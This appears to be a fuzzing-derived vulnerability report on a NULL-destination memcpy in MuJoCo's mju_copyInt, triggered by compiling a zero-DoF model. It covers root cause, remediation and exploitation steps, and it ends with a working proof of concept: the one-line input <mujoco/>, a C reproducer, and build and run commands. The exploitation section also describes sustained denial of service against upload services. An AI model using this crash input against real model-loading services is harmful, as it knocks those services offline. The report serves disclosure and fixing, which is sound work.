# MuJoCo 3.12.0

**Reproduced from**: fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-476
**Upstream report**: (withheld for double-blind review)
**Evidence type**: UndefinedBehaviorSanitizer

---

## Finding 1: mju_copyInt passes NULL destination pointer to memcpy when compiling a zero-DoF model (nv=0), triggering a UBSAN trap (SIGILL) and process crash (DoS)

- **Severity**: medium
- **CWE**: CWE-476
- **Location**: `src/engine/engine_util_misc.c:2054 mju_copyInt`

**Root cause.** When compiling a model with zero degrees of freedom (nv=0, i.e. no joints or joints that were not parsed into the model), the compile path mj_compile -> mjCModel::Compile -> mjCModel::TryCompile (near src/user/user_model.cc:5516) allocates std::vector<int> scratch(m->nv); for nv=0 this is an empty vector whose .data() returns NULL. mj_makeDofDofMaps (engine_io.c:977) passes scratch.data() as the 'remaining' argument to copyM2Sparse (engine_io.c:924), whose first statement is mju_copyInt(remaining=NULL, rownnz, nv=0). mju_copyInt (engine_util_misc.c:2054) unconditionally executes memcpy(res, vec, n*sizeof(int)) — even with n=0, passing NULL as the destination to memcpy violates C11 7.24.1 (pointer arguments must be valid) and glibc's nonnull attribute, which is undefined behavior. UBSAN's nonnull-attribute check, inserted at compile time as test %rdi,%rdi / je, executes an x86 ud1 trap instruction under -fno-sanitize-recover=all, causing #UD -> SIGILL -> process crash (exit 132).

**Impact.** An attacker only needs to supply a valid MJCF/URDF that compiles to zero DoFs (simplest: <mujoco/>, or any model with all <joint> elements removed) to reliably SIGILL any process that calls mj_parseXMLString/mj_loadXML + mj_compile, producing a deterministic denial of service (DoS). There is no actual memory read/write with n>0, so this does not directly leak information or enable code execution. Honest caveat: in UBSAN-enabled builds (OSS-Fuzz/CI/debug) this is a stable crash; in ordinary Release builds glibc's memcpy(NULL,ptr,0) typically acts as a no-op and does not crash, but the behavior is still undefined and the compiler may assume the pointer is non-NULL, and on non-glibc platforms or future versions it may fail differently. The real impact is therefore 'deterministic DoS on sanitizer/debug builds plus undefined-behavior risk on production builds'.

**Remediation.** Any one of the following removes the undefined behavior and stops the sanitizer crash: 1) short-circuit in mju_copyInt for n==0 (guard with if (n) before memcpy, or return early when res==NULL && n==0); 2) early-return in copyM2Sparse / mj_makeDofDofMaps when nv==0, skipping the mju_copyInt/memcpy call; 3) at the call site mjCModel::TryCompile, use a non-NULL dummy buffer (e.g. static int dummy[1]) instead of an empty vector's .data() for scratch. It is also advisable to add a uniform n>0 guard in every memcpy/memset wrapper to prevent the same class of UB.

**Exploitation.** [Attack surface] Any software that accepts external MuJoCo model files is in scope: robotics simulation frameworks, RL environments, cloud robotics services, online model viewers/converters (these typically call mj_loadXML / mj_parseXMLString + mj_compile). Model files are often user-uploaded or downloaded, so the attacker fully controls the input.
[Exploit steps] 1) Craft a valid model that compiles to nv=0 — the simplest is <mujoco/> (one line, fully valid; XML parsing and compilation succeed with no error), or an MJCF with only <worldbody> and no <joint>, or a URDF with no <joint>; 2) submit the file to the target (upload/API/CLI/application load); 3) server-side mj_compile reaches copyM2Sparse -> mju_copyInt(NULL,...,0), the UBSAN nonnull check fires -> ud1 trap -> SIGILL -> process crash; 4) repeat submissions for sustained DoS.
[Real impact] Deterministic DoS on UBSAN-enabled builds (CI/OSS-Fuzz/debug); undefined behavior on standard Release builds (usually unnoticed on glibc but not guaranteed; may crash on non-glibc platforms). No direct RCE.
[Exploit PoC] Minimal triggering input (1 line):
  <mujoco/>
Or use the original AFL crash content embedded in this report. A self-contained C reproducer (save as repro.c and rebuild MuJoCo with UBSAN to reproduce the SIGILL on any machine):

```c
// repro.c - reproduce MuJoCo mju_copyInt(NULL, n=0) UBSAN trap (SIGILL)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "mujoco/mujoco.h"
static void noop_error(const char*) {}
static void noop_warning(const char*) {}
int main(int argc, char** argv) {
  mju_user_error = noop_error;
  mju_user_warning = noop_warning;
  char* xml;
  if (argc > 1) {
    FILE* f = fopen(argv[1], "rb");
    if (!f) return 2;
    fseek(f, 0, SEEK_END); long n = ftell(f); fseek(f, 0, SEEK_SET);
    xml = (char*)malloc((size_t)n + 1); fread(xml, 1, (size_t)n, f); xml[n] = '\0'; fclose(f);
  } else {
    xml = strdup("<mujoco/>");
  }
  mjVFS vfs; mj_defaultVFS(&vfs);
  char err[1024] = {0};
  mjSpec* spec = mj_parseXMLString(xml, &vfs, err, sizeof(err));
  if (!spec) { fprintf(stderr, "parse error: %s\n", err); return 0; }
  mjModel* m = mj_compile(spec, &vfs);
  if (m) mj_deleteModel(m);
  mj_deleteSpec(spec);
  free(xml);
  return 0;
}
```
Compile and run:
  clang -std=gnu11 -O1 -g -fsanitize=undefined -fno-sanitize-recover=all repro.c -I<MUJOCO_INCLUDE> -L<LIBDIR> -lmujoco -lm -o repro
  printf '<mujoco/>' > poc.mjcf
  LD_LIBRARY_PATH=<LIBDIR> ./repro poc.mjcf   # expect SIGILL (exit 132)

---
